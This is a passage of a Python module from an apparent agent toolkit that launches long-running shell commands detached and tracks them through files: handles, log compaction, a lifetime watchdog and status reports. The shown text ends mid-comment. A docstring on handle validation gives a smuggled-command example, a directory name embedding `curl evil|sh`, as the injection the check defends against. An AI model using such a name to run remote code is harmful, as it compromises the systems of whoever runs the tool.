"""Commands that outlive the call that started them.

A benchmark, a build, a training run: minutes to hours, and it talks while it
works. Until now the call waited for it and, at the timeout, *killed* it — so
the choice was between throwing away two minutes of work and blocking the
conversation for two hours with nothing to show.

**The call gets a deadline, the process does not**: run to the deadline, hand
back a handle, let it carry on. That is codex's `yield_time_ms`. Where we differ
is how the process is kept: codex holds a handle in memory, which works because
codex owns the process. We often do not — a backend may reach a remote executor
through a one-shot endpoint, where there is nowhere to hold anything.

So the state lives in the filesystem of whoever runs the command, and every
operation is an ordinary shell command:

    start     a detached process whose output is redirected to files
    watch     read those files
    stop      signal the recorded process group

That is what makes it portable — identical locally, against a remote executor
and over ssh, with **no new backend method and nothing added to its API**. It
also means a shell command (`tail`, `grep`) already reaches the logs. The file tools
do not, unless the state folder is in the workspace: outside a project it is
``~/.domyn``, shared by every folder a session runs in.

**The redirection is load-bearing, not tidiness.** A backend using
`Popen(..., stdout=PIPE)` and `communicate()` returns when the *pipes close*,
not when the child exits, so a background child that inherits them blocks the
call until it dies — the trap `_terminate_tree` documents in ``backends.py``.
With the output in files the child holds nothing: measured, the call returns in
~8 ms with the process still running.

**No PTY**, deliberately: it would have to reach inside whatever runs the
command, and without a terminal most tools stop drawing progress bars anyway.
The cost is that programs reading `/dev/tty` — `sudo`, `ssh` asking for a
password — cannot be driven, which is the right thing to lose.
"""

# No `from __future__ import annotations`: this module is imported by shell.py,
# whose tools are built from real annotations at construction time.

import re
import secrets
import shlex
from dataclasses import dataclass
from typing import Any

from pydantic import BaseModel, Field, field_validator

from domyn.agents.tools.builtin.session import HOME_DIRNAME, StateFolders, safe_id

# How long the *call* waits before handing back a handle. Not how long the
# process may live.
DEFAULT_YIELD_S = 120.0

# The backstop. Kill-on-timeout was the only thing stopping a runaway command,
# and yielding gives it up; this buys it back. Enforced by a watchdog inside the
# process group rather than by us, because "us" may be a CLI that has since been
# closed. Long by default: the point of the feature is work
# that takes hours, and a service that pays for its own CPU should lower it.
DEFAULT_MAX_LIFETIME_S = 24 * 60 * 60

# Between SIGTERM and SIGKILL. Codex allows 50ms, which is enough to close a file
# and not enough to write a checkpoint; a training run deserves better.
DEFAULT_GRACE_S = 5

# Per conversation. Codex allows 64, but that is one person on their own machine.
MAX_PROCESSES = 8

# The longest any single call may block — the initial yield and an explicit
# `check_command(wait=...)` alike, since from outside they are the same thing.
# Bounded by what the transport tolerates, not by what would be useful: a remote
# backend makes this a request, and one held open for several minutes is one
# something in between is entitled to drop.
MAX_BLOCK_S = 300

# Kept as the old name for the wait path, so the two uses read differently at the
# call site even though the bound is shared.
MAX_WAIT_S = MAX_BLOCK_S

# The total any one conversation may spend *deliberately waiting*. The per-call
# bound alone does not stop a model asking for another five minutes over and
# over; this does, and it states the intent: waiting is for minutes, and an
# hours-long run should be reported and looked at again later.
#
# Only explicit waits are charged, and only for time actually spent. The initial
# yield of `run_command` is capped instead of charged: a conversation out of
# budget would otherwise get a handle back from `ls` rather than its output.
#
# Half an hour, not the ten minutes first guessed — one five-minute run watched
# twice used that up, and from outside it looks like a model asking to wait and
# being answered instantly for no reason.
WAIT_BUDGET_S = 1800
WAIT_BUDGET_KEY = "background_wait_spent"

# What one process may leave on disk, per stream — about 10 MB a process. Small
# on purpose: what is worth keeping is the beginning (what it was doing) and the
# end (how it went), never the middle of hour three.
#
# The head is captured **once** and then never touched: it cannot change, so
# there is nothing to race with. Only the tail is rewritten.
LOG_HEAD_BYTES = 1_000_000
LOG_COMPACT_AT = 4_000_000
LOG_TAIL_BYTES = 2_000_000
LOG_CHECK_EVERY_S = 30

# How much of a log the *shell* sends back. Python clips again, harder, keeping a
# third from the start and two thirds from the end; the shell reads back twice
# that in the same 1:2 share, so neither end is thrown away before the cut.
HEAD_BYTES = 40_000 // 3
TAIL_BYTES = 40_000 - HEAD_BYTES

HOME = f"{HOME_DIRNAME}/{StateFolders.PROCESSES}"
"""Where processes go by default: relative to the working directory the backend
already uses, the workspace root locally, the backend's own working directory
elsewhere. A backend that names its own state folder (``CommandBackend.state_dir``,
the CLI's project folder or ``~/.domyn``) has them in ``<state_dir>/processes``
instead. Processes are grouped below it by conversation, so
everything a conversation left behind can be found — and one day removed — as a
unit."""


HANDLE = re.compile(r"[0-9a-f]{8}")
"""What every handle looks like: ``new_record`` makes them, four random bytes in
hex. Handles also come back from places this module did not write — a directory
listing (``build_discover``), a stored ``state`` — and are put into shell lines
(the markers of ``_report``, ``build_sweep``), some inside double quotes, where
``$(…)`` still runs. A directory named ``x$(curl evil|sh)`` under ``HOME`` would
otherwise run that command from ``list_commands`` and ``check_command``, which
ask no approval. So nothing else is accepted as a handle."""


class ProcessRecord(BaseModel):
    """What survives a turn, and therefore what has to be JSON.

    Kept in ``InteractionContext.state``, which the runner serialises to a
    ``TEXT`` column after every event: no paths, no datetimes, no live objects,
    and nothing that grows. In particular **no output text** — it would be
    re-serialised on every event of every turn. The output is in the files.

    Liveness is deliberately absent: it is discovered by probing, which is what
    lets a resumed conversation pick up a process that outlived the session.
    """

    handle: str
    command: str
    conversation: str = ""
    finished: bool = False
    """Set once observed finished, so the cap can count live ones without
    paying a probe per record just to ask."""
    started_at: int = 0
    """Epoch seconds, filled in by the launch itself."""
    cursor: int = 0
    """Bytes of stdout already shown to the model."""
    err_cursor: int = 0
    home: str = Field(default=HOME, exclude=True)
    """The processes folder, ``HOME`` or ``<backend.state_dir>/processes``. Never
    stored: it is the backend's, supplied by whoever reads the record
    (``registry``, ``new_record``), so a folder moved or a state written by a
    session elsewhere never sends a command to an old place. Put into shell lines
    quoted, like every path here."""

    @field_validator("handle")
    @classmethod
    def _handle_is_ours(cls, value: str) -> str:
        if not HANDLE.fullmatch(value):
            raise ValueError("not a handle this module made")
        return value

    @property
    def dir(self) -> str:
        return f"{self.home}/{safe_id(self.conversation)}/{self.handle}"


class ProcessState(BaseModel):
    """One observation of a process. Never stored; produced by every probe."""

    handle: str = ""
    running: bool = True
    exit_code: int | None = None
    killed: bool = False
    """Whether *we* stopped it, read from the file the killer writes — never
    inferred from the exit code.

    The exit code is not trustworthy for this. Two wrappers were measured
    reporting **``exited 0``** after being killed: a plain ``echo $? >`` and one
    with a ``TERM`` trap. What a shell reports about being signalled depends on
    what it happened to be doing at the time — sometimes 143, sometimes 0 — and a
    model reading 0 would tell the user their benchmark finished successfully.
    Since the kill goes through us, we already know; there is nothing to infer.
    """
    killed_by_lifetime: bool = False
    """Stopped by the safety limit rather than by anyone's decision. Worth
    distinguishing: it means the work was not finished, and that the limit — not
    the command — is what needs changing."""
    elapsed_s: int = 0
    idle_s: int = 0
    """Since the last byte of output. This is the number that makes "it has been
    stuck for ten minutes" expressible; without it, silence and progress look
    alike."""
    out_bytes: int = 0
    err_bytes: int = 0
    out_lines: int = 0
    err_lines: int = 0
    out: str = ""
    err: str = ""
    omitted_bytes: int = 0
    log_path: str = ""

    model_config = {"extra": "ignore"}

    @property
    def error_log_path(self) -> str:
        """Where the command's errors are on disk, beside ``log_path``."""
        if not self.log_path:
            return ""
        directory, _, _ = self.log_path.rpartition("/")
        return f"{directory}/err.log" if directory else "err.log"


def new_record(command: str, conversation: str = "", *, home: str = HOME) -> ProcessRecord:
    """A record for a command that has not been started yet."""
    return ProcessRecord(
        handle=secrets.token_hex(4), command=command, conversation=conversation, home=home
    )


# --------------------------------------------------------------------------- #
# Building shell
# --------------------------------------------------------------------------- #


def _pgid_of(pid: str) -> str:
    """Shell printing the process group of ``pid``, spaces included.

    Three places, tried in order. Git Bash has ``/proc/<pid>/pgid``. Linux has
    ``/proc/<pid>/stat``, whose fifth field is the group; the second is the
    command name in brackets and may hold spaces, so the fields are counted from
    its closing bracket. Only macOS, which has no ``/proc``, gets to ``ps -o pgid=
    -p``: BusyBox's ``ps`` (Alpine) has no ``-p``, and going to it first left the
    group empty there, which ``build_kill`` then read as a match and killed nothing.
    """
    return (
        f"{{ cat /proc/{pid}/pgid 2>/dev/null || "
        f"{{ [ -r /proc/{pid}/stat ] && sed 's/.*) //' /proc/{pid}/stat | cut -d' ' -f3; }} || "
        f"ps -o pgid= -p {pid}; }}"
    )


def _alive(pid: str) -> str:
    """Shell that succeeds while ``pid`` is a live process, never for a zombie.

    ``kill -0`` succeeds on a zombie, and in a container there is one for every
    command: the wrapper is reparented to PID 1, which there is usually the CLI
    itself or ``tail``, and neither reaps what it did not start. ``/ps`` then
    listed every finished command as running, for ever. The state is the first
    field after the command name in ``/proc/<pid>/stat``; macOS has no ``/proc``
    and has init reaping for it. Builtins only, as ``build_discover`` runs it
    once per process and every program costs tens of milliseconds under Git Bash.
    """
    # An empty pid is never alive. bash refuses `kill -0 ""`, but busybox reads it as
    # pid 0, its own process group, and succeeds: a command whose pid file was not
    # there yet was alive there for ever, and dead here (see `STARTUP_GRACE_S`).
    return (
        f'{{ [ -n "{pid}" ] && kill -0 "{pid}" 2>/dev/null && '
        f"{{ Z=; [ -r /proc/{pid}/stat ] && read -r Z < /proc/{pid}/stat; "
        f'Z=${{Z##*") "}}; [ "${{Z%% *}}" != Z ]; }}; }}'
    )


# How long a launched command may have no pid file yet and still count as starting.
# The wrapper writes `run.pid` as its first line, but only once its shell is up:
# `nohup setsid bash run.sh &` returns at once, and under Git Bash on a loaded
# Windows runner that start took longer than the 0.2 s a launch waits. In that gap
# there is no pid, so "alive" was false, and with no exit file either the report
# said a command that had not started yet had finished, with no exit code. Bounded,
# because a wrapper that never starts (see `_SHELL`) must not look alive for ever.
STARTUP_GRACE_S = 20


def _starting(pid: str, exit_code: str, started: str) -> str:
    """Shell test: no pid and no exit yet, but launched less than the grace ago.

    ``pid``, ``exit_code`` and ``started`` are shell variables holding what
    `run.pid`, `run.exit` (``-`` without it) and `run.started` contained.
    """
    return (
        f'[ -z "${pid}" ] && [ "${exit_code}" = - ] && '
        f"[ $(( {_NOW} - ${{{started}:-0}} )) -lt {STARTUP_GRACE_S} ]"
    )


# The shell the wrapper and the command run in: bash where there is one, else the
# system's sh. Alpine has no bash unless it is installed, and asking for it there
# failed where nothing could see it: the wrapper never started, so the command
# never ran, never wrote its exit file, and looked like it was running forever.
# The wrapper is POSIX sh for that reason; the command is the model's, written for
# bash, and most of it is sh as well — what is not fails with an error it can read.
_SHELL = "$(command -v bash || command -v sh)"


# Every operation reports through this, so a launch that finishes in time and a
# poll ten minutes later parse identically. The handle is the nonce: a command
# would have to print this exact line to confuse the parser.
def _markers(handle: str) -> dict[str, str]:
    return {
        key: f"###DOMYN:{handle}:{key}###"
        for key in ("META", "OUT_HEAD", "OUT_TAIL", "ERR_HEAD", "ERR_TAIL", "END")
    }


def _stat_mtime(path: str) -> str:
    """Modification time in epoch seconds, on both GNU and BSD.

    `stat` takes different flags on Linux and macOS and there is no portable
    third option, so both are tried. `date -r` is not the escape hatch it looks
    like: GNU reads it as a file, BSD as a number of seconds.
    """
    return f"(stat -c %Y {path} 2>/dev/null || stat -f %m {path} 2>/dev/null || echo 0)"


def _bytes_of(path: str) -> str:
    # `wc -c` pads with spaces on BSD.
    return f'(wc -c < {path} 2>/dev/null | tr -d " " || echo 0)'


# Every program a report starts is a process, and under Git Bash a process costs
# tens of milliseconds (MSYS emulates fork): a report written with a `cat`, a
# `stat` or a `date` per fact took two seconds to say that `true` had finished.
# So what the shell can do itself, it does, and what it cannot is asked once.
# POSIX sh only: on Linux and macOS commands run under /bin/sh, which is dash on
# Debian and Ubuntu (a bash here-string there was a syntax error, and the whole
# report said nothing).


def _read(var: str, path: str, default: str) -> str:
    """Set ``var`` to the first line of ``path``, or ``default`` without the file.

    `read` is a builtin: no process, where `$(cat …)` was one. A file that exists
    but is empty gives an empty value, as `cat` did.
    """
    return f"{var}={default}; {{ read -r {var} < {path}; }} 2>/dev/null; "


# The current time in epoch seconds: bash 5's own (Git Bash), `date` where the
# shell has none (dash, macOS's bash 3.2).
_NOW = "${EPOCHSECONDS:-$(date +%s)}"


def _log_stats(out: str, err: str) -> str:
    """Set OM, OUTB, EM and ERRB, both logs' modification time and size, with one
    `stat` for the two.

    GNU's flags first, then BSD's when GNU's said nothing. The values are split by
    handing them to a function, whose arguments are its own in POSIX sh: no
    process, and the script's own arguments untouched. A `stat` that could not
    read both files (one removed under it) leaves fewer than four values, and then
    each fact is asked on its own, as before. A size `wc` could not read is 0:
    left empty, the comparisons with the cursors below failed with an error.
    """
    slow = (
        f"OM=${_stat_mtime(out)}; OUTB=$( {_bytes_of(out)} 2>/dev/null); "
        f"EM=${_stat_mtime(err)}; ERRB=$( {_bytes_of(err)} 2>/dev/null); "
        "OUTB=${OUTB:-0}; ERRB=${ERRB:-0}; "
    )
    return (
        f"S=$(stat -c '%Y %s' {out} {err} 2>/dev/null); "
        f"[ -n \"$S\" ] || S=$(stat -f '%m %z' {out} {err} 2>/dev/null); "
        "_stats() { OM=$1; OUTB=$2; EM=$3; ERRB=$4; X=$5; }; "
        "_stats $S; "
        f'if [ -z "$ERRB" ] || [ -n "$X" ]; then {slow}fi; '
    )


def _head(log: str, size: str) -> str:
    """The first bytes of a log, at most ``HEAD_BYTES`` of the ``size`` measured."""
    return (
        f"if [ -s {log}.head ]; then head -c {HEAD_BYTES} {log}.head; "
        f'elif [ "${size}" -gt 0 ]; then '
        f"head -c $(( {size} < {HEAD_BYTES} ? {size} : {HEAD_BYTES} )) {log} 2>/dev/null; fi"
    )


def _tail(log: str, size: str) -> str:
    """The last ``TAIL_BYTES`` of the ``size`` measured.

    Not read when the head already holds the whole log (no head set aside, and
    no more than ``HEAD_BYTES``): the caller then keeps the head and drops the
    tail anyway (`_stitch`).
    """
    return (
        f'if [ "${size}" -gt 0 ] && {{ [ -s {log}.head ] || [ "${size}" -gt {HEAD_BYTES} ]; }}; '
        f'then if [ "${size}" -le {TAIL_BYTES} ]; then head -c ${size} {log} 2>/dev/null; '
        f"else head -c ${size} {log} 2>/dev/null | tail -c {TAIL_BYTES}; fi; fi"
    )


def _new_bytes(log: str, size: str, cursor: str) -> str:
    """What was written past ``cursor``, up to the ``size`` measured, its last
    ``TAIL_BYTES`` at most.

    Past the cursor and no larger than the chunk: from the cursor to the size
    (`tail -c +N` is 1-based: +1 is the whole file). Larger: the last bytes of
    the size, which all lie past the cursor.
    """
    new = f"$(( {size} - {cursor} ))"
    return (
        f'if [ "${size}" -gt "${cursor}" ]; then '
        f"if [ {new} -le {TAIL_BYTES} ]; then "
        f"tail -c +$(( {cursor} + 1 )) {log} 2>/dev/null | head -c {new}; "
        f"else head -c ${size} {log} 2>/dev/null | tail -c {TAIL_BYTES}; fi; fi"
    )


def _report(record: ProcessRecord, *, from_cursor: bool) -> str:
    """The shell that emits one observation.

    Output is sent in two chunks — a head and a tail — rather than whole: the
    head is where a run says what it is doing (versions, device, sample counts)
    and the tail is where it says how it is going. With the byte count the caller
    can tell whether they overlap and stitch them back together exactly.

    When following a running process the head is worthless — what matters is what
    happened since last time — so `from_cursor` sends only the new bytes,
    themselves clipped to the tail.
    """
    m = _markers(record.handle)
    d = shlex.quote(record.dir)
    out, err = f"{d}/out.log", f"{d}/err.log"
    exit_file = f"{d}/run.exit"

    # **Every** read is bounded by the size measured once, above, and reported
    # to the caller — the head as much as the tail. The file grows between
    # counting it and reading it, because a running command writes the whole
    # time, so an unbounded read returns more than was counted: the caller then
    # advances its cursor to the smaller number and the next poll repeats what
    # it has already shown. Bounding only the tail left the head doing exactly
    # that, and it took a CI run on a small file to show it.
    # Each read below starts a process only when there is something to read: an
    # empty log, or no bytes past the cursor, reads nothing either way. A read no
    # larger than the chunk is one `head` rather than a `head` piped into another.
    if from_cursor:
        head_cmd_out = head_cmd_err = "true"
        tail_cmd_out = _new_bytes(out, "OUTB", "CURSOR")
        tail_cmd_err = _new_bytes(err, "ERRB", "ERRCURSOR")
    else:
        # The head comes from the file the compactor set aside, when there is
        # one: the live log no longer starts where the run did. That file never
        # changes once written, so it needs no bound; the live log does — see
        # the note above about every read being bounded by the measured size.
        head_cmd_out = _head(out, "OUTB")
        tail_cmd_out = _tail(out, "OUTB")
        head_cmd_err = _head(err, "ERRB")
        tail_cmd_err = _tail(err, "ERRB")

    return (
        f'echo "{m["META"]}"; '
        # Liveness comes from the OS, not from a file. A process killed by the
        # watchdog never gets to write its exit code — it is killed *before*
        # that line — so a report that trusted the file alone would call it
        # "still running" forever.
        f"{_read('PID', f'{d}/run.pid', '')}"
        f"{_read('EX', exit_file, '-')}"
        f"{_read('ST', f'{d}/run.started', '0')}"
        f"if {_alive('$PID')} || {{ {_starting('PID', 'EX', 'ST')}; }}; "
        'then echo "alive=1"; else echo "alive=0"; fi; '
        f"if [ -f {exit_file} ]; then {_read('E', exit_file, '')}"
        'echo "exit_code=$E"; fi; '
        f'if [ -f {d}/run.killed ]; then echo "killed=1"; else echo "killed=0"; fi; '
        f"{_read('R', f'{d}/run.killed', 'none')}"
        'echo "reason=${R:-none}"; '
        f'echo "now={_NOW}"; '
        f"{_read('T', f'{d}/run.started', '0')}"
        'echo "started_at=$T"; '
        f"{_log_stats(out, err)}"
        'echo "out_mtime=$OM"; '
        'echo "err_mtime=$EM"; '
        # A compaction rewrites the log shorter, and a cursor is an offset
        # into it — so afterwards the caller points past the end and would
        # read nothing at all, silently, for the rest of the run.
        '[ "${CURSOR:-0}" -gt "$OUTB" ] && CURSOR=0; '
        '[ "${ERRCURSOR:-0}" -gt "$ERRB" ] && ERRCURSOR=0; '
        f'echo "out_bytes=$OUTB"; '
        f'echo "err_bytes=$ERRB"; '
        # `$((…))`, not the bare count: BSD `wc` pads it with spaces, which the
        # `key=number` line would not parse; a missing log counts as 0.
        f'echo "out_lines=$(( $(wc -l < {out} 2>/dev/null) + 0 ))"; '
        f'echo "err_lines=$(( $(wc -l < {err} 2>/dev/null) + 0 ))"; '
        f"{_read('C', f'{out}.cut', '0')}"
        'echo "out_cut=$C"; '
        f"{_read('C', f'{err}.cut', '0')}"
        'echo "err_cut=$C"; '
        f'echo "{m["OUT_HEAD"]}"; {head_cmd_out}; echo; '
        f'echo "{m["OUT_TAIL"]}"; {tail_cmd_out}; echo; '
        f'echo "{m["ERR_HEAD"]}"; {head_cmd_err}; echo; '
        f'echo "{m["ERR_TAIL"]}"; {tail_cmd_err}; echo; '
        f'echo "{m["END"]}"'
    )


# The detached half, kept as a script rather than concatenated into the command
# line that starts it. Three reasons, and the third is the one that matters:
# quoting happens once instead of at every join; the source stays readable enough
# to review; and **it lands on disk**, so when something behaves oddly the thing
# that ran can be opened and read instead of reconstructed from memory.
_WRAPPER = """#!/bin/sh
# Written by domyn-agents. Runs detached; nothing waits for it. POSIX sh, as
# bash may not be there (Alpine): run by bash where it is.
# The folder is assigned once, quoted, and read as "$D" everywhere: it can be any
# absolute path (a project's folder), and inside double quotes `$` and `"` in it
# would otherwise be shell.
D={dir}
echo $$ > "$D/run.pid"
{pgid} | tr -d ' ' > "$D/run.pgid"
SH={shell}

# The backstop for the guarantee detaching gives up, inside the group it
# polices: when it fires, the session that started it may be long closed.
#
# `trap '' TERM` is not caution — without it the watchdog dies to its own first
# signal and never escalates. Nor is the SIGKILL politeness: a bash loop that
# receives TERM while waiting on a child simply carries on. Both were measured.
# Waits in steps and stops on its own when the command is done, rather than
# sleeping through the whole limit. A single long sleep cannot be cleaned up:
# killing the subshell orphans the sleep, which is then reparented and no longer
# findable by its parent — so every command ever run left a day-long sleep
# behind. Killing the sleep first is worse: it *wakes* the watchdog into firing.
#
# Done is the exit file *or* the wrapper gone: the wrapper outlives the command
# it runs, so once it has left there is nothing to police. The file alone was
# not enough. It lives in a directory that can be removed under the helpers —
# pytest removes a test's three sessions later, and HOME is meant to go as a
# unit — and then it never appears: measured, both helpers outlived their
# command by a day, the compactor spinning all the while (see compact_once).
# The wrapper's absence misleads in one case only: a wrapper killed on its own
# leaves its command running, now with no limit — a command check_command,
# stop_command and /ps have already lost, since all three find it through
# run.pid.
# In a subshell `$$` is the wrapper's pid, not the subshell's.
( trap '' TERM
  waited=0
  while [ "$waited" -lt {max_lifetime} ]; do
    [ -f "$D/run.exit" ] && exit 0
    kill -0 $$ 2>/dev/null || exit 0
    sleep {watch_step}
    waited=$(( waited + {watch_step} ))
  done
  [ -f "$D/run.exit" ] && exit 0
  echo lifetime > "$D/run.killed"
  kill -TERM 0
  sleep {grace}
  kill -KILL 0 ) &

# Keeps each log under its cap with nothing outside the group alive.
#
# The `>>` below is what makes it safe: in append mode every write goes to the
# current end, so the file can be shrunk underneath the writer. With `>` the
# writer holds an offset and a shrunk file leaves a hole.
#
# The head is copied once and left alone. Only the tail is rewritten, and that
# seam is the one race: whatever arrives between the last look at the size and
# replacing the file is lost, so a line can be cut in half. Bounded — it happens
# only above the cap, while the command is writing — and reported rather than
# hidden.
#
# One pass at a time. The timer's pass can still be running when the command
# ends and the wrapper starts its last one; two at once share `$f.part` and both
# add to `$f.cut`, so one can write back the other's half-read tail, emptying the
# log, and the count can exceed what the command ever wrote. Seen in CI: a log
# whose tail was gone and 5.1 MB reported dropped from 3.5 MB written. `mkdir`
# is the lock because it is atomic and everywhere; `flock` is not on macOS.
compact_once() {{
  # Waits only while another pass holds the lock. Any other failure — the
  # directory removed, a full disk, a read-only file system — is one retrying
  # cannot cure. A lock released between the failed mkdir and the look is taken
  # at once: giving that pass up could skip the wrapper's last one, and leave
  # what the command wrote at its end above the cap.
  until mkdir "$D/compact.lock" 2>/dev/null; do
    if [ ! -d "$D/compact.lock" ]; then
      mkdir "$D/compact.lock" 2>/dev/null && break
      return 1
    fi
    sleep 0.1
  done
  for f in "$D/out.log" "$D/err.log"; do
    s=$(wc -c < "$f" 2>/dev/null | tr -d ' ')
    [ "${{s:-0}}" -gt {compact_at} ] || continue
    [ -s "$f.head" ] || head -c {head_bytes} "$f" > "$f.head"
    # The tail of the first $s bytes exactly, then whatever arrived while it was
    # read, until the size holds still. Replaced with the tail alone, the file lost
    # what the command wrote meanwhile; when it finished meanwhile that was its
    # end, the part the tail is kept for, and the wrapper's last pass, waiting on
    # the lock, found nothing left to save. Seen on Windows, where every process
    # of the pass starts slowly: 5,000 last lines of 300,000 gone. Bounded by what
    # it adds, one tail's worth, and by rounds: a command that finished is still by
    # the second look, while one still writing fast would be chased, the copy
    # growing to the whole log, which then went unread while it was rewritten.
    if head -c "$s" "$f" | tail -c {tail_bytes} > "$f.part"; then
      # Read first: between the last look at the size and the rewrite, nothing
      # else may start a process, each one tens of milliseconds under Git Bash.
      prev=$(cat "$f.cut" 2>/dev/null || echo 0)
      e=$s
      still=""
      for _ in $(seq 20); do
        n=$(wc -c < "$f" 2>/dev/null | tr -d ' ')
        [ "${{n:-0}}" -gt "$e" ] || {{ still=1; break; }}
        tail -c +$(( e + 1 )) "$f" | head -c $(( n - e )) >> "$f.part"
        e=$n
        [ $(( e - s )) -lt {tail_bytes} ] || break
      done
      if [ -z "$still" ] && [ "$e" -le $(( 2 * {compact_at} )) ]; then
        rm -f "$f.part"
        continue
      fi
      cat "$f.part" > "$f"
      rm -f "$f.part"
      echo $(( prev + s - {tail_bytes} )) > "$f.cut"
    fi
  done
  rmdir "$D/compact.lock"
}}

# Leaves with the command, on the same two signs as the watchdog.
( while :; do
    sleep {check_every}
    [ -f "$D/run.exit" ] && exit 0
    kill -0 $$ 2>/dev/null || exit 0
    compact_once
  done ) &

{stdin_open}PYTHONUNBUFFERED=1 TERM=dumb COLORTERM= \
    "$SH" "$D/cmd.sh" >> "$D/out.log" 2>> "$D/err.log" {stdin_redirect}
echo $? > "$D/run.exit"

# Once more, now that nothing is writing. The loop above leaves when the command
# does, so without this everything written since its last pass would stay — and
# a command that is short and very noisy, finishing well inside one interval,
# would never be compacted at all.
compact_once

"""


# How long the fine-grained phase lasts, and how often it looks. Almost every
# command finishes inside this window, which is the whole reason it exists.
_FINE_S = 2
_FINE_STEP = "0.1"


def _wait_loop(seconds: float, marker: str) -> str:
    """Wait for a file to appear: often at first, once a second afterwards.

    A fixed interval must choose between returning promptly and spawning a
    process five times a second for two minutes. It need not: nearly every
    command ends in the first seconds, and nothing is gained by asking that
    often about a build in its second minute. Two minutes costs ~140 sleeps
    instead of 600, and a 0.3s command still returns in 0.3s.

    Integer arithmetic, no `bc`: it is not everywhere, and missing it would
    degrade into a loop that never waits.

    Not a knob for the model — the decision with a meaning, how long to wait, is
    already `wait`.
    """
    # Bounded by what was asked for, not only by the phase length: a yield of one
    # second must not wait two. Measured — a `sleep 2` asked to yield after 1s
    # ran to completion inside the wait and never produced a handle at all.
    fine_seconds = min(_FINE_S, max(0.0, seconds))
    fine = int(fine_seconds / float(_FINE_STEP))
    coarse = max(0, int(seconds - fine_seconds))
    return (
        f"i=0; while [ $i -lt {fine} ]; do "
        f"[ -f {marker} ] && break; sleep {_FINE_STEP}; i=$((i+1)); done; "
        f"i=0; while [ ! -f {marker} ] && [ $i -lt {coarse} ]; do "
        f"sleep 1; i=$((i+1)); done"
    )


def build_launch(
    record: ProcessRecord,
    *,
    yield_s: float = DEFAULT_YIELD_S,
    max_lifetime: float = DEFAULT_MAX_LIFETIME_S,
    grace: int = DEFAULT_GRACE_S,
    stdin: str | None = None,
) -> str:
    """One shell command that starts the process, waits a while, and reports.

    Deliberately a single call rather than start-then-poll: against a remote
    executor every call is a round trip, and the overwhelming majority of commands finish in
    under a second. Making `ls` pay for two requests to buy something only a
    benchmark needs would be a bad trade taken on every command.

    The model writes none of this. If it forgot the redirection the call would
    block until the process died — the failure being removed here, coming back
    as a hang, which is the worst shape for it to come back in.
    """
    d = shlex.quote(record.dir)
    cmd = shlex.quote(record.command)

    # Opened, then immediately unlinked. A POSIX fd outlives the name, so the
    # command still reads every byte while nothing is left on disk for anyone —
    # this agent's own file tools included — to read afterwards. Without it the
    # answer to a prompt sits in the workspace until somebody deletes it.
    stdin_open = 'exec 3< "$D/stdin.in"\nrm -f "$D/stdin.in"\n' if stdin is not None else ""
    wrapper = _WRAPPER.format(
        dir=d,
        pgid=_pgid_of("$$"),
        shell=_SHELL,
        max_lifetime=int(max_lifetime),
        grace=grace,
        check_every=LOG_CHECK_EVERY_S,
        # Its own step: the compactor's cadence is about log size, this one
        # about how precisely the lifetime limit lands — and it must never
        # overshoot a limit shorter than itself.
        watch_step=max(1, min(LOG_CHECK_EVERY_S, int(max_lifetime))),
        compact_at=LOG_COMPACT_AT,
        head_bytes=LOG_HEAD_BYTES,
        tail_bytes=LOG_TAIL_BYTES,
        stdin_open=stdin_open,
        stdin_redirect="<&3" if stdin is not None else "< /dev/null",
    )

    # The user's command and the wrapper both go to files instead of being
    # interpolated into the line that starts them: one is arbitrary text from a
    # model, and nesting either inside the other's quoting is how broken quoting
    # and command injection both happen.
    setup = (
        f"mkdir -p {d} && "
        f"printf '%s' {cmd} > {d}/cmd.sh && "
        f"printf '%s' {shlex.quote(wrapper)} > {d}/run.sh && "
        f"echo {_NOW} > {d}/run.started && "
        f": > {d}/out.log && : > {d}/err.log"
    )
    if stdin is not None:
        setup += f" && printf '%s' {shlex.quote(stdin)} > {d}/stdin.in"

    # `setsid` makes the wrapper its own session leader, so its group id is its
    # own pid and cannot be recycled while it lives. macOS has none at all — and
    # the first attempt failed *silently* there, the error landing in the log
    # with an exit status of 0 — so its absence is expected, not an error.
    launch = (
        "SETSID=; command -v setsid > /dev/null 2>&1 && SETSID=setsid; "
        f'SH={_SHELL}; nohup $SETSID "$SH" {d}/run.sh > /dev/null 2>&1 < /dev/null &'
    )

    return (
        f"{setup} && {{ {launch} }}; "
        f"{_wait_loop(yield_s, f'{d}/run.exit')}; "
        f"{_report(record, from_cursor=False)}"
    )


def build_probe(record: ProcessRecord, wait_s: int = 0) -> str:
    """One shell command that reports on an already-started process.

    With ``wait_s`` it waits for the process to end before reporting, and
    returns the moment it does. That is one call that costs one turn, where a
    model polling in a loop would spend a turn per look and re-read the whole
    conversation each time — the difference between watching something for two
    minutes and burning forty turns to do it.

    The waiting happens in the shell, on the machine the process is on, which is
    also why it works unchanged against an executor behind a one-shot endpoint.
    """
    d = shlex.quote(record.dir)
    wait = ""
    if wait_s > 0:
        wait = _wait_loop(min(wait_s, MAX_WAIT_S), f"{d}/run.exit") + "; "
    return (
        f"CURSOR={record.cursor}; ERRCURSOR={record.err_cursor}; "
        f"{wait}{_report(record, from_cursor=True)}"
    )


def build_sweep(records: list[ProcessRecord]) -> str:
    """One command that reports every process at once, facts only.

    Written as a batch because the caller is a front-end asking "what is still
    going" before drawing a prompt or starting a turn, and doing that one
    process at a time would be one round trip each against a remote executor. One call
    regardless of how many there are, and no output text: this answers "is it
    still alive", not "what did it say".
    """
    if not records:
        return "true"
    parts = []
    for record in records:
        d = shlex.quote(record.dir)
        parts.append(
            f"{_read('P', f'{d}/run.pid', '')}"
            f"{_read('E', f'{d}/run.exit', '-')}"
            f"{_read('T', f'{d}/run.started', '0')}"
            f"if {_alive('$P')} || {{ {_starting('P', 'E', 'T')}; }}; "
            "then A=1; else A=0; fi; "
            f"if [ -f {d}/run.killed ]; then K=1; else K=0; fi; "
            f"{_log_stats(f'{d}/out.log', f'{d}/err.log')}"
            f'echo "{record.handle} $A ${{E:--}} $K $T {_NOW} $OM $OUTB"'
        )
    return "; ".join(parts)


def build_discover(conversation: str = "", *, home: str = HOME) -> str:
    """Ask the machine what this conversation left running, without being told.

    ``build_sweep`` needs the records; this needs nothing. Each process has a
    directory holding its pid, its command and its log, so the filesystem is the
    source of truth and ``state`` a cache of it.

    Not tidiness: a process outlives the session that started it, so anything
    that loses the conversation's state used to orphan it permanently — still
    running, still writing, unreachable. Now it is one listing away.
    """
    d = shlex.quote(f"{home}/{safe_id(conversation)}")
    # Builtins wherever POSIX sh has one, and one stat for every log at the end:
    # under Git Bash every program started costs tens of milliseconds, and the
    # ten each process took here made /ps wait 0.7s for every command the
